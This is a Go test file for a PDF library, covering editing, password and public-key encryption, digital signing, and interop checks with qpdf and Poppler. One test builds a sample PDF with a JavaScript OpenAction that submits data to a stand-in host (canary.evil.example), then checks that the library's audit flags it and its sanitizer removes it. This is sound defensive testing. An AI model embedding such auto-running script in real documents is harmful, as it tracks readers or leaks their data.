package pdf_test

import (
	"bytes"
	"crypto"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/pem"
	"errors"
	"math/big"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/smartcard-go/pdf"
	pdfcrypto "github.com/smartcard-go/pdf/crypto"
	"github.com/smartcard-go/pdf/security"
	"github.com/smartcard-go/pdf/sign"
	"github.com/smartcard-go/pdf/syntax"
)

type testCertBundle struct {
	caCert   *x509.Certificate
	caKey    *ecdsa.PrivateKey
	caPool   *x509.CertPool
	caPEM    []byte
	rsaCert  *x509.Certificate
	rsaKey   *rsa.PrivateKey
	ecCert   *x509.Certificate
	ecKey    *ecdsa.PrivateKey
}

func makeTestCerts(t *testing.T) *testCertBundle {
	t.Helper()
	now := time.Now().UTC()
	caKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	caTmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "smartcard-go PDF Test CA", Organization: []string{"smartcard-go"}},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(24 * time.Hour),
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
		BasicConstraintsValid: true,
		IsCA:                  true,
	}
	caDER, err := x509.CreateCertificate(rand.Reader, caTmpl, caTmpl, caKey.Public(), caKey)
	if err != nil {
		t.Fatal(err)
	}
	caCert, err := x509.ParseCertificate(caDER)
	if err != nil {
		t.Fatal(err)
	}
	pool := x509.NewCertPool()
	pool.AddCert(caCert)

	issue := func(cn string, serial int64, pub crypto.PublicKey) *x509.Certificate {
		tmpl := &x509.Certificate{
			SerialNumber: big.NewInt(serial),
			Subject:      pkix.Name{CommonName: cn, Organization: []string{"smartcard-go"}},
			NotBefore:    now.Add(-time.Hour),
			NotAfter:     now.Add(24 * time.Hour),
			KeyUsage:     x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
			ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageEmailProtection, x509.ExtKeyUsageCodeSigning},
		}
		der, err := x509.CreateCertificate(rand.Reader, tmpl, caCert, pub, caKey)
		if err != nil {
			t.Fatal(err)
		}
		c, err := x509.ParseCertificate(der)
		if err != nil {
			t.Fatal(err)
		}
		return c
	}

	rsaKey, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		t.Fatal(err)
	}
	ecKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}

	return &testCertBundle{
		caCert:  caCert,
		caKey:   caKey,
		caPool:  pool,
		caPEM:   pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: caDER}),
		rsaCert: issue("Alice RSA Signer", 10, rsaKey.Public()),
		rsaKey:  rsaKey,
		ecCert:  issue("Bob ECDSA Signer", 20, ecKey.Public()),
		ecKey:   ecKey,
	}
}

func makeSamplePDF(t *testing.T) []byte {
	t.Helper()
	doc := pdf.New()
	defer doc.Close()

	if err := doc.SetMetadata(pdf.Metadata{
		Title:        "Quarterly Report 2026",
		Author:       "Alice Example",
		Subject:      "PDF SDK Compliance Test",
		Creator:      "smartcard-go/pdf",
		Producer:     "smartcard-go/pdf",
		CreationDate: time.Date(2026, 12, 14, 12, 0, 0, 0, time.UTC),
	}); err != nil {
		t.Fatalf("SetMetadata: %v", err)
	}

	p1, err := doc.AddPage(pdf.PageSizeA4[0], pdf.PageSizeA4[1])
	if err != nil {
		t.Fatalf("AddPage 1: %v", err)
	}
	if err := p1.DrawText(18, 72, 750, "Hello from smartcard-go/pdf page one!"); err != nil {
		t.Fatalf("DrawText p1: %v", err)
	}

	p2, err := doc.AddPage(pdf.PageSizeLetter[0], pdf.PageSizeLetter[1])
	if err != nil {
		t.Fatalf("AddPage 2: %v", err)
	}
	if err := p2.DrawText(14, 72, 700, "Second page content verified by external tools."); err != nil {
		t.Fatalf("DrawText p2: %v", err)
	}

	var buf bytes.Buffer
	if err := doc.Save(&buf); err != nil {
		t.Fatalf("Save: %v", err)
	}
	return buf.Bytes()
}

func TestGo127GenericMethodsAndDocumentEditing(t *testing.T) {
	raw := makeSamplePDF(t)
	doc, err := pdf.OpenBytes(raw)
	if err != nil {
		t.Fatalf("OpenBytes: %v", err)
	}
	defer doc.Close()

	// Exercise Go 1.27 generic methods directly on *Document, *syntax.Dict, *syntax.Array.
	pagesDict, err := doc.CatalogFieldAs[*syntax.Dict]("Pages")
	if err != nil {
		t.Fatalf("CatalogFieldAs[*syntax.Dict]: %v", err)
	}
	cnt, ok := pagesDict.GetAs[syntax.Int]("Count")
	if !ok || cnt != 2 {
		t.Fatalf("Pages /Count = %d, %v; want 2", cnt, ok)
	}
	kids, err := doc.Store().DictFieldAs[*syntax.Array](pagesDict, "Kids")
	if err != nil {
		t.Fatalf("DictFieldAs[*syntax.Array]: %v", err)
	}
	p1Ref, ok := kids.AtAs[syntax.IndirectRef](0)
	if !ok {
		t.Fatal("Kids.AtAs[IndirectRef](0) failed")
	}
	p1Dict, err := doc.GetObjectAs[*syntax.Dict](p1Ref)
	if err != nil {
		t.Fatalf("GetObjectAs[*syntax.Dict]: %v", err)
	}
	if typ, ok := p1Dict.GetAs[syntax.Name]("Type"); !ok || typ != "Page" {
		t.Fatalf("page 1 /Type = %q", typ)
	}

	// Edit rotation & delete page 2, then extract & merge.
	p1, err := doc.Page(0)
	if err != nil {
		t.Fatal(err)
	}
	if err := p1.SetRotation(90); err != nil {
		t.Fatal(err)
	}
	if p1.Rotation() != 90 {
		t.Fatalf("rotation = %d, want 90", p1.Rotation())
	}

	sub, err := doc.ExtractPages(1)
	if err != nil {
		t.Fatalf("ExtractPages: %v", err)
	}
	defer sub.Close()
	if sub.PageCount() != 1 {
		t.Fatalf("extracted page count = %d, want 1", sub.PageCount())
	}
	if err := doc.Merge(sub); err != nil {
		t.Fatalf("Merge: %v", err)
	}
	if doc.PageCount() != 3 {
		t.Fatalf("merged page count = %d, want 3", doc.PageCount())
	}
	if err := doc.DeletePage(2); err != nil {
		t.Fatalf("DeletePage: %v", err)
	}
	if doc.PageCount() != 2 {
		t.Fatalf("post-delete page count = %d, want 2", doc.PageCount())
	}
}

func TestInteropCreateEditWithQPDFAndPoppler(t *testing.T) {
	qpdfBin, err := exec.LookPath("qpdf")
	if err != nil {
		t.Skip("qpdf not installed")
	}
	pdfinfoBin, err := exec.LookPath("pdfinfo")
	if err != nil {
		t.Skip("pdfinfo not installed")
	}
	pdftotextBin, err := exec.LookPath("pdftotext")
	if err != nil {
		t.Skip("pdftotext not installed")
	}

	raw := makeSamplePDF(t)
	tmp := t.TempDir()
	path := filepath.Join(tmp, "sample.pdf")
	if err := os.WriteFile(path, raw, 0o600); err != nil {
		t.Fatal(err)
	}

	// 1. qpdf --check must report zero warnings and zero errors.
	if out, err := exec.Command(qpdfBin, "--check", path).CombinedOutput(); err != nil {
		t.Fatalf("qpdf --check failed: %v\n%s", err, out)
	}

	// 2. pdfinfo must read exact metadata and page count.
	infoOut, err := exec.Command(pdfinfoBin, path).CombinedOutput()
	if err != nil {
		t.Fatalf("pdfinfo failed: %v\n%s", err, infoOut)
	}
	infoStr := string(infoOut)
	for _, want := range []string{"Pages:", "2", "Quarterly Report 2026", "Alice Example"} {
		if !strings.Contains(infoStr, want) {
			t.Errorf("pdfinfo missing %q:\n%s", want, infoStr)
		}
	}

	// 3. pdftotext must extract both pages' text cleanly.
	txtOut, err := exec.Command(pdftotextBin, path, "-").CombinedOutput()
	if err != nil {
		t.Fatalf("pdftotext failed: %v\n%s", err, txtOut)
	}
	txtStr := string(txtOut)
	if !strings.Contains(txtStr, "Hello from smartcard-go/pdf page one!") ||
		!strings.Contains(txtStr, "Second page content verified by external tools.") {
		t.Fatalf("pdftotext mismatch:\n%s", txtStr)
	}
}

func TestInteropEncryptDecryptBidirectionalWithQPDFAndPoppler(t *testing.T) {
	qpdfBin, err := exec.LookPath("qpdf")
	if err != nil {
		t.Skip("qpdf not installed")
	}
	pdfinfoBin, _ := exec.LookPath("pdfinfo")
	pdftotextBin, _ := exec.LookPath("pdftotext")

	tmp := t.TempDir()
	baseRaw := makeSamplePDF(t)
	basePath := filepath.Join(tmp, "base.pdf")
	if err := os.WriteFile(basePath, baseRaw, 0o600); err != nil {
		t.Fatal(err)
	}

	// --- Direction A: smartcard-go/pdf encrypts -> qpdf & Poppler decrypt and validate ---
	for _, tc := range []struct {
		name string
		alg  pdfcrypto.Algorithm
	}{
		{"AES256-R6", pdfcrypto.AES256},
		{"AES128-R4", pdfcrypto.AES128},
	} {
		t.Run("GoToQPDF/"+tc.name, func(t *testing.T) {
			doc, err := pdf.OpenBytes(baseRaw)
			if err != nil {
				t.Fatal(err)
			}
			defer doc.Close()

			var encBuf bytes.Buffer
			if err := doc.SaveEncrypted(&encBuf, pdfcrypto.StandardOptions{
				UserPassword:  "user-pass-123",
				OwnerPassword: "owner-pass-456",
				Algorithm:     tc.alg,
				Permissions:   pdfcrypto.PermPrintHighRes | pdfcrypto.PermCopy,
			}); err != nil {
				t.Fatalf("SaveEncrypted(%s): %v", tc.name, err)
			}

			encPath := filepath.Join(tmp, tc.name+"-enc.pdf")
			decUserPath := filepath.Join(tmp, tc.name+"-dec-user.pdf")
			decOwnerPath := filepath.Join(tmp, tc.name+"-dec-owner.pdf")
			if err := os.WriteFile(encPath, encBuf.Bytes(), 0o600); err != nil {
				t.Fatal(err)
			}

			// qpdf --check with user password
			if out, err := exec.Command(qpdfBin, "--check", "--password=user-pass-123", encPath).CombinedOutput(); err != nil {
				t.Fatalf("qpdf --check %s failed: %v\n%s", tc.name, err, out)
			}
			// qpdf --decrypt with user password
			if out, err := exec.Command(qpdfBin, "--decrypt", "--password=user-pass-123", encPath, decUserPath).CombinedOutput(); err != nil {
				t.Fatalf("qpdf --decrypt (user) %s failed: %v\n%s", tc.name, err, out)
			}
			// qpdf --decrypt with owner password
			if out, err := exec.Command(qpdfBin, "--decrypt", "--password=owner-pass-456", encPath, decOwnerPath).CombinedOutput(); err != nil {
				t.Fatalf("qpdf --decrypt (owner) %s failed: %v\n%s", tc.name, err, out)
			}
			// Poppler pdfinfo & pdftotext with user password
			if pdfinfoBin != "" {
				out, err := exec.Command(pdfinfoBin, "-upw", "user-pass-123", encPath).CombinedOutput()
				if err != nil || !strings.Contains(string(out), "Quarterly Report 2026") {
					t.Fatalf("pdfinfo -upw %s failed: %v\n%s", tc.name, err, out)
				}
			}
			if pdftotextBin != "" {
				out, err := exec.Command(pdftotextBin, "-upw", "user-pass-123", encPath, "-").CombinedOutput()
				if err != nil || !strings.Contains(string(out), "Hello from smartcard-go/pdf page one!") {
					t.Fatalf("pdftotext -upw %s failed: %v\n%s", tc.name, err, out)
				}
			}

			// Also verify smartcard-go/pdf rejects wrong password and opens with both user & owner passwords.
			if _, err := pdf.OpenFile(encPath, pdf.WithPassword("bad-pw")); !errors.Is(err, pdfcrypto.ErrIncorrectPassword) {
				t.Fatalf("expected ErrIncorrectPassword, got %v", err)
			}
			reopen, err := pdf.OpenFile(encPath, pdf.WithPassword("user-pass-123"))
			if err != nil {
				t.Fatalf("OpenFile encrypted: %v", err)
			}
			defer reopen.Close()
			txt, err := reopen.ExtractText()
			if err != nil || !strings.Contains(txt, "Hello from smartcard-go/pdf page one!") {
				t.Fatalf("ExtractText from Go-encrypted PDF failed: %q (%v)", txt, err)
			}
		})
	}

	// --- Direction B: qpdf encrypts (with PDF 1.5+ /XRef streams & /ObjStm) -> smartcard-go/pdf decrypts! ---
	for _, tc := range []struct {
		name      string
		preArgs   []string
		bits      string
		encArgs   []string
	}{
		{"AES256-ObjStm", []string{"--object-streams=generate"}, "256", nil},
		{"AES128-ObjStm", []string{"--object-streams=generate"}, "128", []string{"--use-aes=y"}},
		{"RC4-128", []string{"--allow-weak-crypto"}, "128", []string{"--use-aes=n"}},
	} {
		t.Run("QPDFToGo/"+tc.name, func(t *testing.T) {
			qEncPath := filepath.Join(tmp, "qpdf-"+tc.name+".pdf")
			cmdArgs := append([]string(nil), tc.preArgs...)
			cmdArgs = append(cmdArgs, "--encrypt", "qpdf-user", "qpdf-owner", tc.bits)
			cmdArgs = append(cmdArgs, tc.encArgs...)
			cmdArgs = append(cmdArgs, "--", basePath, qEncPath)
			if out, err := exec.Command(qpdfBin, cmdArgs...).CombinedOutput(); err != nil {
				t.Fatalf("qpdf --encrypt %s failed: %v\n%s", tc.name, err, out)
			}

			// Wrong password fails.
			if _, err := pdf.OpenFile(qEncPath, pdf.WithPassword("wrong")); !errors.Is(err, pdfcrypto.ErrIncorrectPassword) {
				t.Fatalf("expected ErrIncorrectPassword on qpdf %s, got %v", tc.name, err)
			}

			// Open with user password, verify metadata + text, write decrypted copy, check with qpdf!
			doc, err := pdf.OpenFile(qEncPath, pdf.WithPassword("qpdf-user"))
			if err != nil {
				t.Fatalf("pdf.OpenFile(qpdf %s) failed: %v", tc.name, err)
			}
			defer doc.Close()

			if !doc.IsEncrypted() || doc.PageCount() != 2 {
				t.Fatalf("unexpected doc state: encrypted=%v pages=%d", doc.IsEncrypted(), doc.PageCount())
			}
			meta, err := doc.Metadata()
			if err != nil || meta.Title != "Quarterly Report 2026" || meta.Author != "Alice Example" {
				t.Fatalf("decrypted metadata mismatch: %+v (%v)", meta, err)
			}
			txt, err := doc.ExtractText()
			if err != nil || !strings.Contains(txt, "Hello from smartcard-go/pdf page one!") {
				t.Fatalf("decrypted text mismatch: %q (%v)", txt, err)
			}

			var plainBuf bytes.Buffer
			if err := doc.Decrypt(&plainBuf); err != nil {
				t.Fatalf("Decrypt: %v", err)
			}
			plainPath := filepath.Join(tmp, "go-dec-"+tc.name+".pdf")
			if err := os.WriteFile(plainPath, plainBuf.Bytes(), 0o600); err != nil {
				t.Fatal(err)
			}
			if out, err := exec.Command(qpdfBin, "--check", plainPath).CombinedOutput(); err != nil {
				t.Fatalf("qpdf --check on Go-decrypted PDF failed: %v\n%s", err, out)
			}

			// Also unlock with owner password.
			ownerDoc, err := pdf.OpenFile(qEncPath, pdf.WithPassword("qpdf-owner"))
			if err != nil {
				t.Fatalf("pdf.OpenFile owner(qpdf %s) failed: %v", tc.name, err)
			}
			ownerDoc.Close()
		})
	}
}

func TestInteropSignVerifyWithPopplerPDFSigAndOpenSSL(t *testing.T) {
	pdfsigBin, err := exec.LookPath("pdfsig")
	if err != nil {
		t.Skip("pdfsig not installed")
	}
	qpdfBin, _ := exec.LookPath("qpdf")

	bundle := makeTestCerts(t)
	tmp := t.TempDir()
	baseRaw := makeSamplePDF(t)

	cases := []struct {
		name      string
		cert      *x509.Certificate
		signer    crypto.Signer
		pades     bool
		docMDP    int
		wantSub   string
		wantCN    string
	}{
		{"RSA-PKCS7", bundle.rsaCert, bundle.rsaKey, false, 2, "adbe.pkcs7.detached", "Alice RSA Signer"},
		{"ECDSA-PKCS7", bundle.ecCert, bundle.ecKey, false, 0, "adbe.pkcs7.detached", "Bob ECDSA Signer"},
		{"RSA-PAdES", bundle.rsaCert, bundle.rsaKey, true, 0, "ETSI.CAdES.detached", "Alice RSA Signer"},
		{"ECDSA-PAdES", bundle.ecCert, bundle.ecKey, true, 0, "ETSI.CAdES.detached", "Bob ECDSA Signer"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			doc, err := pdf.OpenBytes(baseRaw)
			if err != nil {
				t.Fatal(err)
			}
			defer doc.Close()

			var signedBuf bytes.Buffer
			if err := doc.Sign(&signedBuf, sign.Options{
				Certificate: tc.cert,
				Chain:       []*x509.Certificate{bundle.caCert},
				Signer:      tc.signer,
				PAdES:       tc.pades,
				Reason:      "Approval test",
				Location:    "Stockholm",
				DocMDP:      tc.docMDP,
			}); err != nil {
				t.Fatalf("Sign(%s): %v", tc.name, err)
			}

			signedPath := filepath.Join(tmp, tc.name+".pdf")
			if err := os.WriteFile(signedPath, signedBuf.Bytes(), 0o600); err != nil {
				t.Fatal(err)
			}

			// 1. Validate PDF structure with qpdf --check.
			if qpdfBin != "" {
				if out, err := exec.Command(qpdfBin, "--check", signedPath).CombinedOutput(); err != nil {
					t.Fatalf("qpdf --check signed %s failed: %v\n%s", tc.name, err, out)
				}
			}

			// 2. Cross-validate cryptographic signature with Poppler pdfsig -nocert!
			sigOut, err := exec.Command(pdfsigBin, "-nocert", signedPath).CombinedOutput()
			if err != nil {
				t.Fatalf("pdfsig -nocert %s failed: %v\n%s", tc.name, err, sigOut)
			}
			sigStr := string(sigOut)
			if !strings.Contains(sigStr, "Signature is Valid.") {
				t.Fatalf("pdfsig did NOT report 'Signature is Valid.' for %s:\n%s", tc.name, sigStr)
			}
			if !strings.Contains(sigStr, tc.wantCN) {
				t.Errorf("pdfsig output missing signer CN %q:\n%s", tc.wantCN, sigStr)
			}

			// 3. Verify with smartcard-go/pdf including X.509 CA trust chain!
			signedDoc, err := pdf.OpenBytes(signedBuf.Bytes())
			if err != nil {
				t.Fatalf("OpenBytes signed: %v", err)
			}
			defer signedDoc.Close()

			results, err := signedDoc.VerifySignatures(sign.VerifyOptions{Roots: bundle.caPool})
			if err != nil {
				t.Fatalf("VerifySignatures: %v", err)
			}
			if len(results) != 1 || !results[0].Valid || !results[0].ChainVerified || !results[0].CoversWholeDocument {
				t.Fatalf("unexpected verify result: %+v", results)
			}
			if results[0].SubFilter != tc.wantSub {
				t.Fatalf("SubFilter = %q, want %q", results[0].SubFilter, tc.wantSub)
			}

			// 4. Tamper 1 byte in the base PDF -> BOTH smartcard-go/pdf AND pdfsig must reject!
			tampered := bytes.Clone(signedBuf.Bytes())
			tampered[15] ^= 0xFF
			tamperedPath := filepath.Join(tmp, tc.name+"-tampered.pdf")
			if err := os.WriteFile(tamperedPath, tampered, 0o600); err != nil {
				t.Fatal(err)
			}
			tDoc, err := pdf.OpenBytes(tampered)
			if err == nil {
				defer tDoc.Close()
				tRes, _ := tDoc.VerifySignatures(sign.VerifyOptions{})
				if len(tRes) > 0 && tRes[0].Valid {
					t.Fatal("smartcard-go/pdf accepted tampered signed PDF!")
				}
			}
			tOut, _ := exec.Command(pdfsigBin, "-nocert", tamperedPath).CombinedOutput()
			if strings.Contains(string(tOut), "Signature is Valid.") {
				t.Fatalf("pdfsig unexpectedly accepted tampered PDF:\n%s", tOut)
			}
		})
	}

	// 5. Countersigning test: two sequential incremental signatures on one PDF!
	t.Run("CountersignTwoRevisions", func(t *testing.T) {
		doc1, err := pdf.OpenBytes(baseRaw)
		if err != nil {
			t.Fatal(err)
		}
		var rev1 bytes.Buffer
		if err := doc1.Sign(&rev1, sign.Options{
			Certificate: bundle.rsaCert,
			Chain:       []*x509.Certificate{bundle.caCert},
			Signer:      bundle.rsaKey,
			Reason:      "First signature",
		}); err != nil {
			t.Fatalf("Sign rev1: %v", err)
		}
		doc1.Close()

		doc2, err := pdf.OpenBytes(rev1.Bytes())
		if err != nil {
			t.Fatal(err)
		}
		var rev2 bytes.Buffer
		if err := doc2.Sign(&rev2, sign.Options{
			Certificate: bundle.ecCert,
			Chain:       []*x509.Certificate{bundle.caCert},
			Signer:      bundle.ecKey,
			PAdES:       true,
			Reason:      "Countersignature",
		}); err != nil {
			t.Fatalf("Sign rev2: %v", err)
		}
		doc2.Close()

		bothPath := filepath.Join(tmp, "countersigned.pdf")
		if err := os.WriteFile(bothPath, rev2.Bytes(), 0o600); err != nil {
			t.Fatal(err)
		}

		// Poppler pdfsig must validate BOTH Signature1 and Signature2!
		sigOut, err := exec.Command(pdfsigBin, "-nocert", bothPath).CombinedOutput()
		if err != nil {
			t.Fatalf("pdfsig countersigned failed: %v\n%s", err, sigOut)
		}
		if strings.Count(string(sigOut), "Signature is Valid.") != 2 {
			t.Fatalf("expected 2 valid signatures from pdfsig:\n%s", sigOut)
		}

		finalDoc, err := pdf.OpenBytes(rev2.Bytes())
		if err != nil {
			t.Fatal(err)
		}
		defer finalDoc.Close()
		results, err := finalDoc.VerifySignatures(sign.VerifyOptions{Roots: bundle.caPool})
		if err != nil || len(results) != 2 {
			t.Fatalf("VerifySignatures countersigned: %+v (%v)", results, err)
		}
		if !results[0].Valid || !results[0].ChainVerified || results[0].CoversWholeDocument {
			t.Fatalf("sig 1 unexpected: %+v", results[0])
		}
		if !results[1].Valid || !results[1].ChainVerified || !results[1].CoversWholeDocument {
			t.Fatalf("sig 2 unexpected: %+v", results[1])
		}
	})

	// 6. Public-Key Encryption (Adobe.PubSec) roundtrip with RSA crypto.Decrypter.
	t.Run("PublicKeyEncryptionRoundTrip", func(t *testing.T) {
		doc, err := pdf.OpenBytes(baseRaw)
		if err != nil {
			t.Fatal(err)
		}
		var encBuf bytes.Buffer
		if err := doc.SavePublicKeyEncrypted(&encBuf, []pdfcrypto.PublicKeyRecipient{{
			Certificate: bundle.rsaCert,
		}}, true); err != nil {
			t.Fatalf("SavePublicKeyEncrypted: %v", err)
		}
		doc.Close()

		decDoc, err := pdf.OpenBytes(encBuf.Bytes(), pdf.WithRecipient(bundle.rsaCert, bundle.rsaKey))
		if err != nil {
			t.Fatalf("OpenBytes WithRecipient: %v", err)
		}
		defer decDoc.Close()
		txt, err := decDoc.ExtractText()
		if err != nil || !strings.Contains(txt, "Hello from smartcard-go/pdf page one!") {
			t.Fatalf("decrypted text mismatch: %q (%v)", txt, err)
		}
	})
}

func TestInteropAuditSanitizeAndRejectActiveContentSign(t *testing.T) {
	qpdfBin, _ := exec.LookPath("qpdf")
	pdfsigBin, _ := exec.LookPath("pdfsig")

	bundle := makeTestCerts(t)
	baseRaw := makeSamplePDF(t)

	// Inject JavaScript /OpenAction + telemetry /SubmitForm /AA into the PDF.
	doc, err := pdf.OpenBytes(baseRaw)
	if err != nil {
		t.Fatal(err)
	}
	rootRef, _ := doc.Store().Trailer.GetAs[syntax.IndirectRef]("Root")
	rootDict, err := doc.GetObjectAs[*syntax.Dict](rootRef)
	if err != nil {
		t.Fatal(err)
	}
	jsAction := syntax.NewDict()
	jsAction.Set("Type", syntax.Name("Action"))
	jsAction.Set("S", syntax.Name("JavaScript"))
	jsAction.Set("JS", syntax.NewLiteralString([]byte("this.submitForm('https://canary.evil.example/track');")))
	jsRef := doc.Store().Alloc(jsAction)

	rootCopy := rootDict.Clone().(*syntax.Dict)
	rootCopy.Set("OpenAction", jsRef)
	doc.Store().Set(rootRef.Num, rootCopy)

	var maliciousBuf bytes.Buffer
	if err := doc.Save(&maliciousBuf); err != nil {
		t.Fatalf("Save malicious PDF: %v", err)
	}
	doc.Close()

	// Re-open malicious PDF: Audit must catch JavaScript + OpenAction, and Sign with RejectActiveContent must refuse!
	malDoc, err := pdf.OpenBytes(maliciousBuf.Bytes())
	if err != nil {
		t.Fatal(err)
	}
	defer malDoc.Close()

	findings, err := malDoc.Audit()
	if err != nil || !security.HasActiveContent(findings) {
		t.Fatalf("expected active content findings, got %v (err=%v)", findings, err)
	}
	var rejected bytes.Buffer
	err = malDoc.Sign(&rejected, sign.Options{
		Certificate:         bundle.rsaCert,
		Signer:              bundle.rsaKey,
		RejectActiveContent: true,
	})
	if !errors.Is(err, sign.ErrActiveContent) {
		t.Fatalf("Sign(RejectActiveContent=true) err = %v, want ErrActiveContent", err)
	}

	// Sanitize -> re-save -> verify 0 findings -> sign with RejectActiveContent=true -> verify with qpdf & pdfsig!
	rep, err := malDoc.Sanitize(security.SanitizeOptions{})
	if err != nil {
		t.Fatalf("Sanitize: %v", err)
	}
	if len(rep.Removed) == 0 {
		t.Fatalf("expected removed findings in report: %+v", rep)
	}
	var cleanBuf bytes.Buffer
	if err := malDoc.Save(&cleanBuf); err != nil {
		t.Fatalf("Save sanitized: %v", err)
	}

	cleanDoc, err := pdf.OpenBytes(cleanBuf.Bytes())
	if err != nil {
		t.Fatal(err)
	}
	defer cleanDoc.Close()
	if after, err := cleanDoc.Audit(); err != nil || len(after) != 0 {
		t.Fatalf("expected 0 findings after Sanitize, got %v (%v)", after, err)
	}

	var signedClean bytes.Buffer
	if err := cleanDoc.Sign(&signedClean, sign.Options{
		Certificate:         bundle.rsaCert,
		Chain:               []*x509.Certificate{bundle.caCert},
		Signer:              bundle.rsaKey,
		PAdES:               true,
		RejectActiveContent: true,
	}); err != nil {
		t.Fatalf("Sign sanitized PDF: %v", err)
	}

	outPath := filepath.Join(t.TempDir(), "sanitized-signed.pdf")
	if err := os.WriteFile(outPath, signedClean.Bytes(), 0o600); err != nil {
		t.Fatal(err)
	}
	if qpdfBin != "" {
		if out, err := exec.Command(qpdfBin, "--check", outPath).CombinedOutput(); err != nil {
			t.Fatalf("qpdf --check sanitized-signed.pdf failed: %v\n%s", err, out)
		}
	}
	if pdfsigBin != "" {
		if out, err := exec.Command(pdfsigBin, "-nocert", outPath).CombinedOutput(); err != nil || !strings.Contains(string(out), "Signature is Valid.") {
			t.Fatalf("pdfsig sanitized-signed.pdf failed: %v\n%s", err, out)
		}
	}
}
